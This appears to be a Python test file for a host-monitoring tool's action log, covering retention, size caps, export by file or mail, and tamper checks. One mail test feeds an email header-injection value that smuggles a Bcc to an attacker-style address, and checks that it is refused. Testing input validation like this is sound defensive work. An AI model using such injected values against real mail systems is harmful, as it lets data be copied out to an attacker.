        self.assertEqual(len(s["expired"]), 2)

    def test_the_live_day_closes_even_without_new_actions(self):
        actionlog.append([self.act(t=T0)], now=T0)
        actionlog.retention_tick({}, now=T0 + 2 * DAY, notify_send=lambda t: None)
        self.assertEqual(len(actionlog.load_chain()["segs"]), 1)

    def test_delete(self):
        self.fill(3)
        out = io.StringIO()
        with mock.patch.object(actionlog, "_is_root", return_value=True), redirect_stdout(out):
            rc = actionlog.expired_cli("delete", authorize=lambda p, a: "mauricio",
                                       cfg={}, ask=lambda q: "")
        self.assertEqual(rc, 0)   # at the real time (before T0) nothing has expired: nothing to choose
        with mock.patch("time.time", return_value=T0 + 92.5 * DAY), \
                mock.patch.object(actionlog, "_is_root", return_value=True), redirect_stdout(out):
            rc = actionlog.expired_cli("delete", authorize=lambda p, a: "mauricio", cfg={}, ask=lambda q: "")
        self.assertEqual(rc, 0, out.getvalue())
        st = actionlog.load_chain()
        removed = {r["name"] for r in st["removed"]}
        self.assertEqual(len(removed), 2)
        self.assertFalse(removed & {s["name"] for s in st["segs"]})
        self.assertFalse(any((config.state_dir() / n).exists() for n in removed))
        self.assertEqual(st["removed"][0]["by"], "mauricio")
        last = self.lines()[-1]
        self.assertEqual((last["kind"], last["how"]), ("actions_removed", "delete"))
        self.assertTrue(actionlog.verify()["ok"], actionlog.verify())
        self.assertEqual(self.recorded[-1]["kind"], "actions_removed")

    def expired_now(self):
        return mock.patch("time.time", return_value=T0 + 92.5 * DAY)

    def test_the_choice_needs_an_arx_account(self):
        self.fill(2)
        with self.expired_now(), mock.patch.object(actionlog, "_is_root", return_value=True), \
                redirect_stdout(io.StringIO()):
            rc = actionlog.expired_cli("delete", authorize=lambda p, a: None, cfg={})
        self.assertEqual(rc, 1)
        self.assertEqual(len(actionlog.load_chain()["segs"]), 1)

    def test_export_to_a_file(self):
        self.fill(2)
        dest = os.path.join(self.d, "out.jsonl.gz")
        with self.expired_now(), mock.patch.object(actionlog, "_is_root", return_value=True), \
                redirect_stdout(io.StringIO()):
            rc = actionlog.expired_cli(None, authorize=lambda p, a: "m", cfg={},
                                       ask=lambda q, it=iter(["exportar", dest]): next(it))
        self.assertEqual(rc, 0)
        self.assertEqual(oct(os.stat(dest).st_mode & 0o777), "0o600")
        lines = [json.loads(x) for x in gzip.decompress(Path(dest).read_bytes()).split(b"\n") if x]
        self.assertEqual(lines[0]["arx_actions_export"], 1)
        self.assertEqual(sum(1 for x in lines if x.get("kind") == "action"), 1)
        self.assertEqual(actionlog.load_chain()["removed"][-1]["to"], dest)
        with self.expired_now(), mock.patch.object(actionlog, "_is_root", return_value=True), \
                redirect_stdout(io.StringIO()):
            self.fill(1)

    def test_export_never_overwrites(self):
        self.fill(2)
        dest = os.path.join(self.d, "exists")
        Path(dest).write_text("mine")
        with self.expired_now(), mock.patch.object(actionlog, "_is_root", return_value=True), \
                redirect_stdout(io.StringIO()):
            rc = actionlog.expired_cli("export", output=dest, authorize=lambda p, a: "m", cfg={})
        self.assertEqual(rc, 1)
        self.assertEqual(Path(dest).read_text(), "mine")
        self.assertEqual(len(actionlog.load_chain()["segs"]), 1)

    def test_mail_asks_the_address_and_uses_arx_s_mail_server(self):
        self.fill(2)
        sent = []
        cfg = {"export": {"sinks": [{"name": "mail", "type": "smtp", "host": "smtp.example.com",
                                     "from": "arx@example.com", "to": ["ops@example.com"]}]}}
        asked = []

        def ask(q):
            asked.append(q)
            return "auditor@example.org"
        with self.expired_now(), mock.patch.object(actionlog, "_is_root", return_value=True), \
                redirect_stdout(io.StringIO()):
            rc = actionlog.expired_cli("mail", authorize=lambda p, a: "m", cfg=cfg, ask=ask,
                                       sender=lambda *a, **k: sent.append((a, k)))
        self.assertEqual(rc, 0)
        self.assertIn("dirección", asked[0])
        args, kw = sent[0]
        self.assertEqual(args[4], ["auditor@example.org"])
        name, data, maintype, sub = kw["attachments"][0]
        self.assertTrue(name.endswith(".jsonl.gz"))
        self.assertIn(b"arx_actions_export", gzip.decompress(data))
        self.assertEqual(actionlog.load_chain()["removed"][-1]["how"], "mail")

    def test_mail_refused_or_without_a_server_removes_nothing(self):
        self.fill(2)
        cfg = {"export": {"sinks": [{"name": "mail", "type": "smtp", "host": "h", "from": "a@b.c", "to": ["x@y.z"]}]}}
        for c, to, sender in (({}, "a@b.co", mock.Mock()), (cfg, "not an address", mock.Mock()),
                              (cfg, "a@b.co\nBcc: x@evil.example", mock.Mock()),
                              (cfg, "a@b.co", mock.Mock(side_effect=OSError("refused")))):
            with self.expired_now(), mock.patch.object(actionlog, "_is_root", return_value=True), \
                    redirect_stdout(io.StringIO()):
                rc = actionlog.expired_cli("mail", to=to, authorize=lambda p, a: "m", cfg=c, sender=sender)
            self.assertEqual(rc, 1)
            self.assertEqual(len(actionlog.load_chain()["segs"]), 1)
            if sender.side_effect is None:
                sender.assert_not_called()

    def test_big_exports_go_in_parts(self):
        self.fill(2)
        sent = []
        cfg = {"export": {"sinks": [{"name": "m", "type": "smtp", "host": "h", "from": "a@b.c", "to": ["x@y.z"]}]}}
        segs = actionlog.status(cfg, now=T0 + 92.5 * DAY)["expired"]
        with mock.patch.object(actionlog, "MAIL_PART_BYTES", 100):
            actionlog.mail(segs, "a@b.co", cfg, sender=lambda *a, **k: sent.append(k["attachments"][0]))
        self.assertGreater(len(sent), 1)
        self.assertTrue(sent[0][0].endswith(f".part1of{len(sent)}"))
        self.assertIn(b"arx_actions_export", gzip.decompress(b"".join(s[1] for s in sent)))

    def low_and_high(self, days, runs=40, last_low=False):
        """Days with program runs of bob from /tmp (low value) and one sudo of alice (high value) each; with
        `last_low`, the day ends with a run (a line the size cap takes out)."""
        for d in range(days):
            t = T0 + d * DAY
            lines = [actionlog.action("exec_file", actionlog.who_session(1001, 9, euid=1001),
                                      {"path": f"/tmp/f/x{i}", "args": "y" * 200}, t, "strong", ["kernel_session"],
                                      None, src="test", now=t) for i in range(runs)]
            keep = [self.act(t=t, command=f"keep-{d}")]
            actionlog.append(keep + lines if last_low else lines + keep, now=t)

    def cap_to(self, cap, now, sent=None, days=90):
        with mock.patch.object(actionlog, "settings", return_value={"enabled": True, "retention_days": days,
                                                                    "max_bytes": cap}):
            actionlog.retention_tick({}, now=now, notify_send=(sent.append if sent is not None else lambda t: None))

    def test_the_size_cap_takes_out_low_value_first_and_keeps_what_matters(self):
        self.low_and_high(4, last_low=True)
        self.cap_to(10 ** 9, T0 + 4 * DAY)                    # the last day closes
        before = actionlog.status({}, now=T0 + 4 * DAY)["bytes"]
        sent = []
        self.cap_to(before // 2, T0 + 4 * DAY + 1, sent)
        st = actionlog.load_chain()
        self.assertEqual(st.get("removed") or [], [])        # no day went: none had reached its retention
        self.assertTrue(any(s.get("compacted") for s in st["segs"]))
        self.assertLessEqual(actionlog.status({}, now=T0 + 4 * DAY + 1)["bytes"], before // 2)
        kept = [a["object"]["command"] for a in actionlog.read("alice", what=("sudo",))]
        self.assertEqual(kept, [f"keep-{d}" for d in range(4)])     # every high-value line stays
        r = actionlog.verify()
        self.assertTrue(r["ok"], r)
        self.assertIn("actions_compacted", [r["kind"] for r in self.recorded])
        sealed = [x for p in actionlog.files() for x in actionlog._lines(p) if x.get("kind") == "actions_compacted"]
        self.assertTrue(sealed)
        self.assertEqual(sealed[0]["segments"][0]["dropped"], {"exec_file|bob": 40})
        self.assertTrue(any("tope" in t and "línea(s) de programas ejecutados sin privilegios" in t for t in sent), sent)

    def test_the_flooder_goes_first(self):
        """A day where bob went past its quota: bob's runs go before alice's."""
        t = T0
        mk = lambda uid, ses, i: actionlog.action("exec_file", actionlog.who_session(uid, ses, euid=uid),  # noqa: E731
                                                  {"path": f"/tmp/f/x{i}", "args": "y" * 200}, t, "strong",
                                                  ["kernel_session"], None, src="test", now=t)
        sample = actionlog._Sample()
        sample.add(mk(1001, 9, 0))
        flood = actionlog._many("bob", actionlog.who_session(1001, 9), "exec_file", "/tmp/f", sample, mk(1001, 9, 0),
                                t, "quota")
        actionlog.append([mk(1000, 3, i) for i in range(20)] + [mk(1001, 9, i) for i in range(40)] + [flood], now=t)
        actionlog.append([self.act(t=T0 + DAY)], now=T0 + DAY)
        size = actionlog.status({}, now=T0 + DAY)["bytes"]
        self.cap_to(size - 1000, T0 + DAY + 1)
        runs = [a for a in actionlog.read(what=("exec_file",))]
        self.assertEqual({a["who"]["user"] for a in runs}, {"alice"})
        self.assertEqual(len(runs), 20)
        self.assertTrue(actionlog.verify()["ok"])

    def test_past_the_cap_with_only_high_value_nothing_goes_and_it_is_said(self):
        self.fill(4)
        self.cap_to(10 ** 9, T0 + 4 * DAY)
        sent = []
        self.cap_to(100, T0 + 4 * DAY + 1, sent)
        self.cap_to(100, T0 + 4 * DAY + 60, sent)
        st = actionlog.load_chain()
        self.assertEqual(st.get("removed") or [], [])
        self.assertEqual(len(actionlog.read("alice")), 4)
        over = [t for t in sent if "nunca se van solas" in t]
        self.assertEqual(len(over), 1, sent)                  # once a day, not every sweep
        self.assertTrue(actionlog.verify()["ok"])

    def test_a_jump_of_the_wall_clock_takes_no_day_out(self):
        self.fill(4)                       # closed now, by the time Arx has seen pass
        self.cap_to(10 ** 9, T0 + 4 * DAY)
        self.cap_to(3000, T0 + 400 * DAY, [], days=2)
        self.assertEqual(actionlog.load_chain().get("removed") or [], [])
        self.assertTrue(actionlog.verify()["ok"])

    def test_the_size_cap_removes_days_only_past_their_retention(self):
        with mock.patch.object(actionlog.obstime, "mark", return_value=None):      # days closed long ago
            self.fill(4)
        self.cap_to(10 ** 9, T0 + 4 * DAY)
        sent = []
        self.cap_to(3000, T0 + 4 * DAY + 1, sent, days=2)
        st = actionlog.load_chain()
        self.assertTrue(st["removed"])
        self.assertEqual({r["how"] for r in st["removed"]}, {"size_cap"})
        horizon = T0 + 4 * DAY + 1 - 2 * DAY
        self.assertTrue(all(float(r["t1"]) < horizon for r in st["removed"]))
        self.assertTrue(actionlog.verify()["ok"])
        self.assertIn("actions_removed", [r["kind"] for r in self.recorded])
        self.assertTrue(any("quitó" in t.lower() for t in sent), sent)

    def test_a_compacted_day_needs_its_sealed_line_and_its_incident(self):
        self.low_and_high(3)
        self.cap_to(10 ** 9, T0 + 3 * DAY)
        before = actionlog.status({}, now=T0 + 3 * DAY)["bytes"]
        self.cap_to(before // 2, T0 + 3 * DAY + 1)
        self.assertTrue(actionlog.verify()["ok"])
        with mock.patch.object(actionlog, "_incident_view", return_value=({}, [], None, set())):
            r = actionlog.verify()       # the witness does not have it: a compaction made by hand
        self.assertFalse(r["ok"])
        seg = config.state_dir() / next(s["name"] for s in actionlog.load_chain()["segs"] if s.get("compacted"))
        seg.write_bytes(seg.read_bytes() + b"\n")       # changed after the compaction
        self.assertFalse(actionlog.verify()["ok"])

    def test_the_size_cap_is_told_in_advance_at_80_percent(self):
        self.fill(3)
        actionlog.retention_tick({}, now=T0 + 3 * DAY, notify_send=lambda t: None)   # the last day closes first
        size = actionlog.status({}, now=T0 + 3 * DAY)["bytes"]
        sent = []
        cap = int(size / 0.85)
        with mock.patch.object(actionlog, "settings", return_value={"enabled": True, "retention_days": 90,
                                                                    "max_bytes": cap}):
            actionlog.retention_tick({}, now=T0 + 3 * DAY, notify_send=sent.append)
            actionlog.retention_tick({}, now=T0 + 3 * DAY + 60, notify_send=sent.append)
        warn = [t for t in sent if "tope" in t]
        self.assertEqual(len(warn), 1, sent)                # once, not every sweep
        self.assertIn("el resto se queda hasta su plazo", warn[0])
        self.assertEqual(actionlog.load_chain().get("removed") or [], [])     # warned, nothing removed yet
        self.assertEqual([r["kind"] for r in self.recorded if r["kind"] == "actions_size_warning"],
                         ["actions_size_warning"])
        with mock.patch.object(actionlog, "settings", return_value={"enabled": True, "retention_days": 90,
                                                                    "max_bytes": size * 4}):
            actionlog.retention_tick({}, now=T0 + 3 * DAY + 120, notify_send=sent.append)
        self.assertNotIn("cap_warned", actionlog.load_state().get("retention", {}))   # rearmed below 70 %

    def test_lowering_the_cap_below_what_it_takes_is_refused(self):
        from arx.modules import config_cli
        self.fill(2)
        with mock.patch.object(actionlog, "used_bytes", return_value=40 << 20):
            ok, msg = config_cli.change("actions.max_mb", "16", word_ok=lambda: True)
        self.assertFalse(ok)
        self.assertIn("arx users expired", msg)
        self.assertIn("40", msg)
        with mock.patch.object(actionlog, "used_bytes", return_value=10 << 20), \
                mock.patch("arx.modules.response.record"):
            ok, _msg = config_cli.change("actions.max_mb", "16", word_ok=lambda: True)
        self.assertTrue(ok)

    def test_the_settings_are_bounded(self):
        self.assertEqual(actionlog.settings({"actions": {"retention_days": 1}})["retention_days"], 7)
        self.assertEqual(actionlog.settings({"actions": {"retention_days": True}})["retention_days"], 90)
        self.assertEqual(actionlog.settings({})["max_bytes"], 256 << 20)


# ── the commands ─────────────────────────────────────────────────────────────
class Commands(Isolated):
    def run_cli(self, fn, *a, **k):
        out = io.StringIO()
        with mock.patch.object(actionlog, "_is_root", return_value=True), redirect_stdout(out), \
                mock.patch.object(actionlog, "_raw", return_value=out):
            rc = fn(*a, **k)
        return rc, out.getvalue()

    def test_what_an_account_did(self):
        a = self.act("package_install", package="htop", version="3.3.0-1", t=T0)
        b = self.act("sudo", t=T0 + 1, command="systemctl restart web")
        w = actionlog.action("task_create", {"loginuid": None, "user": "alice", "uid": 1000},
                             {"path": "/var/spool/cron/crontabs/alice"}, T0 + 2, "weak", ["owner", "dates"])
        actionlog.append([a, b, w], now=T0 + 3)
        st = actionlog.load_state()
        actionlog._index(st, [a, b, w])
        actionlog._save_state(st)
        rc, out = self.run_cli(actionlog.actions_cli, "alice")
        self.assertEqual(rc, 0)
        self.assertIn("instaló el paquete htop 3.3.0-1", out)
        self.assertIn("2 fuerte", out)
        self.assertIn("débil: solo el dueño del fichero", out)
        rc, out = self.run_cli(actionlog.actions_cli, None)
        self.assertIn("alice: 3", out)
        rc, out = self.run_cli(actionlog.actions_cli, "alice", as_json=True)
        self.assertEqual(json.loads(out)["total"], 3)

    def test_who_reads(self):
        self.assertIn("sesión 3", actionlog.who_text(actionlog.who_session(1000, 3, euid=0)))
        self.assertIn("como root", actionlog.who_text(actionlog.who_session(1000, 3, euid=0)))
        self.assertIn("mauricio", actionlog.who_text({**actionlog.who_session(1000, 3), "arx_account": "mauricio"}))
        self.assertIn("servicio", actionlog.who_text(actionlog.who_service(33, exe="/usr/sbin/nginx")))

    def test_every_kind_reads(self):
        for what, fn in actionlog.WHAT_TEXT.items():
            with self.subTest(what):
                self.assertNotIn("{", fn({}))
        self.assertEqual(set(actionlog.REASONS) >= {"kernel_audit", "owner", "near_command"}, True)

    def test_root_only(self):
        with mock.patch.object(actionlog, "_is_root", return_value=False), redirect_stdout(io.StringIO()):
            self.assertEqual(actionlog.actions_cli("alice"), 2)
            self.assertEqual(actionlog.expired_cli("delete"), 2)
            self.assertEqual(actionlog.retention_cli(), 2)
            self.assertEqual(actionlog.verify_cli(), 2)

    def test_retention_changes_through_the_configuration(self):
        calls = []
        rc, out = self.run_cli(actionlog.retention_cli, 120, change=lambda k, v, by="cli": calls.append((k, v))
                               or (True, "ok"))
        self.assertEqual(rc, 0)
        self.assertEqual(calls, [("actions.retention_days", "120")])
        rc, out = self.run_cli(actionlog.retention_cli, 3, change=lambda *a, **k: (True, ""))
        self.assertEqual(rc, 1)

    def test_verify_says_it(self):
        actionlog.append([self.act()], now=T0)
        rc, out = self.run_cli(actionlog.verify_cli)
        self.assertEqual(rc, 0)
        self.assertIn("✓", out)

    def test_the_cli_wires_the_orders(self):
        from arx import cli
        p = cli.build_parser() if hasattr(cli, "build_parser") else None
        if p is None:
            self.skipTest("no parser builder")
        a = p.parse_args(["users", "actions", "alice", "--days", "7"])
        self.assertEqual((a.uaction, a.account, a.days), ("actions", "alice", 7))
        a = p.parse_args(["users", "expired", "mail", "--to", "x@y.z"])
        self.assertEqual((a.uaction, a.choice, a.to), ("expired", "mail", "x@y.z"))
        a = p.parse_args(["users", "retention", "--days", "120"])
        self.assertEqual(a.days, 120)


# ── where it plugs in ────────────────────────────────────────────────────────
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from _cuentas_fake import _Gate  # noqa: E402


class TheGateTellsTheWindowsOnlyToTheGuardian(_Gate):
    def test_windows(self):
        self.start()
        self.k.windows = [{"account": "ana", "loginuid": 1000, "ses": 7, "since": 1.0, "until": 2e9, "b_since": 0}]
        with self.as_guardian():
            got = self.ask({"op": "windows"})
        self.assertEqual(got["windows"], [{"account": "ana", "loginuid": 1000, "ses": 7, "since": 1.0, "until": 2e9}])
        self.assertNotIn("windows", self.ask({"op": "windows"}) or {})     # another process: not its business
        self.assertNotIn("windows", self.ask({"op": "status"}))


class PlugsIn(Isolated):
    def test_integrity_keeps_the_snapshot_of_the_sweep(self):
        from arx.modules import integrity
        with mock.patch.object(integrity, "groups", return_value={}):
            snap, _ = integrity.snapshot(cached=True)
        self.assertIs(integrity.last_snapshot(5.0), snap)
        with mock.patch("time.monotonic", return_value=time.monotonic() + 60):
            self.assertIsNone(integrity.last_snapshot(5.0))

    def test_the_exec_watcher_hands_over_login_sessions_only(self):
        from arx.modules import execfanwatch
        seen = []
        for cg, n in (("0::/user.slice/user-1000.slice/session-3.scope\n", 1),
                      ("0::/user.slice/user-1000.slice/user@1000.service/app.slice/x.scope\n", 0),
                      ("0::/system.slice/docker-1.scope\n", 0)):
            seen.clear()
            with mock.patch.object(execfanwatch, "_read", return_value=cg), \
                    mock.patch.object(sessexec, "note", side_effect=lambda efd, pid, c: seen.append(c)):
                self.assertIsNone(execfanwatch._snapshot(3, 4242, ""))
            self.assertEqual(len(seen), n, cg)

    def test_the_netlink_reader_tells_execs_and_exits(self):
        from arx.modules import execwatch
        with mock.patch.object(sessexec, "observe_exec") as oe, mock.patch.object(sessexec, "observe_exit") as ox, \
                mock.patch("arx.modules.procring.observe_exec"), mock.patch("arx.modules.kexec.observe_exec"), \
                mock.patch("arx.modules.procring.observe_exit"):
            execwatch._observe(execwatch.PROC_EVENT_EXEC, 7)
            execwatch._observe(execwatch.PROC_EVENT_EXIT, 7)
        oe.assert_called_once_with(7)
        ox.assert_called_once_with(7, None)

    def test_a_tampered_action_log_is_said_while_learning_too(self):
        from arx.modules import guard
        self.assertTrue(guard.learning_keeps(actionlog._tamper_finding({"what": "edited"})))

    def test_the_guard_sweep_collects(self):
        import inspect
        from arx.modules import guard
        self.assertIn("actionlog.collect(cfg)", inspect.getsource(guard.sweep))

    def test_auditd_writers_keep_the_inode_and_the_effective_uid(self):
        from arx.modules import sensors
        sensors._writers = {}
        self.addCleanup(setattr, sensors, "_writers", None)
        recs = [f"type=SYSCALL msg=audit({T0:.3f}:300): arch=c00000b7 syscall=56 success=yes exit=3 ppid=1 pid=77 "
                "auid=1000 uid=1000 euid=0 ses=3 comm=\"tee\" exe=\"/usr/bin/tee\" key=\"arx_cfg\"",
                f"type=CWD msg=audit({T0:.3f}:300): cwd=\"/root\"",
                f"type=PATH msg=audit({T0:.3f}:300): item=1 name=\"/etc/cron.d/x\" inode=4242 dev=fd:01 "
                "nametype=CREATE"]
        self.assertTrue(sensors._note_writer(recs))
        w = sensors.writers_of("/etc/cron.d/x")[-1]
        self.assertEqual((w["ino"], w["euid"], w["auid"]), ("4242", "0", "1000"))

    def test_the_dpkg_lock_is_watched_when_there_is_one(self):
        from arx.modules import sensors
        real = os.path.exists
        with mock.patch("os.path.exists", side_effect=lambda p: p == "/var/lib/dpkg/lock" or real(p)), \
                mock.patch.object(sensors, "kcover", create=True), mock.patch("arx.modules.kcover.audit_rules",
                                                                             return_value=[]), \
                mock.patch("arx.modules.filewatch.sensitive_files", return_value=[]), \
                mock.patch("arx.modules.auditrules.rule_problem", return_value=None):
            rules = sensors._wanted_rules()
        self.assertIn(["-w", "/var/lib/dpkg/lock", "-p", "w", "-k", "arx_pkg"], rules)

    def test_mail_carries_the_attachment(self):
        from arx.export import transports
        sent = []

        class SMTP:
            def __init__(self, *a, **k):
                pass

            def __enter__(self):
                return self

            def __exit__(self, *a):
                return False

            def starttls(self, context=None):
                pass

            def send_message(self, msg):
                sent.append(msg)
        with mock.patch("smtplib.SMTP", SMTP):
            transports.send_mail("smtp.example.com", 587, "starttls", "a@example.com", ["b@example.org"], "s", "body",
                                 attachments=[("x.jsonl.gz", b"\x1f\x8bdata", "application", "gzip")])
        parts = list(sent[0].iter_attachments())
        self.assertEqual(parts[0].get_filename(), "x.jsonl.gz")
        self.assertEqual(parts[0].get_content(), b"\x1f\x8bdata")

    def test_the_retention_is_a_setting_that_asks_for_an_account(self):
        from arx.modules import config_cli
        schema = config_cli._schema()
        self.assertEqual((schema["actions.retention_days"]["default"], schema["actions.max_mb"]["default"]), (90, 256))
        asked = []
        ok, _msg = config_cli.change("actions.retention_days", "30", word_ok=lambda: asked.append(1) or False)
        self.assertFalse(ok)
        self.assertEqual(asked, [1])
        ok, _msg = config_cli.change("actions.retention_days", "180", word_ok=lambda: True)
        self.assertTrue(ok)
        self.assertEqual(actionlog.settings()["retention_days"], 180)


class TheAccountCard(Isolated):
    def test_the_inventory_and_the_explanation_see_what_it_did(self):
        from arx.modules import users
        a = self.act("package_install", package="htop", version="1", t=T0)
        actionlog.append([a], now=T0)
        st = actionlog.load_state()
        actionlog._index(st, [a])
        actionlog._save_state(st)
        self.assertIn("arx users actions alice", users.recorded_line("alice"))
        self.assertIsNone(users.recorded_line("nobody"))
        ctx = {"known": {}, "shadow": {}, "root": "", "logins": {}, "base": {}}
        acc = {"name": "alice", "access": {"keys": []}}
        tl = users.timeline(acc, ctx)
        self.assertTrue(any("instaló el paquete htop" in what and "fuerte" in what for _t, what in tl), tl)


if __name__ == "__main__":
    unittest.main()
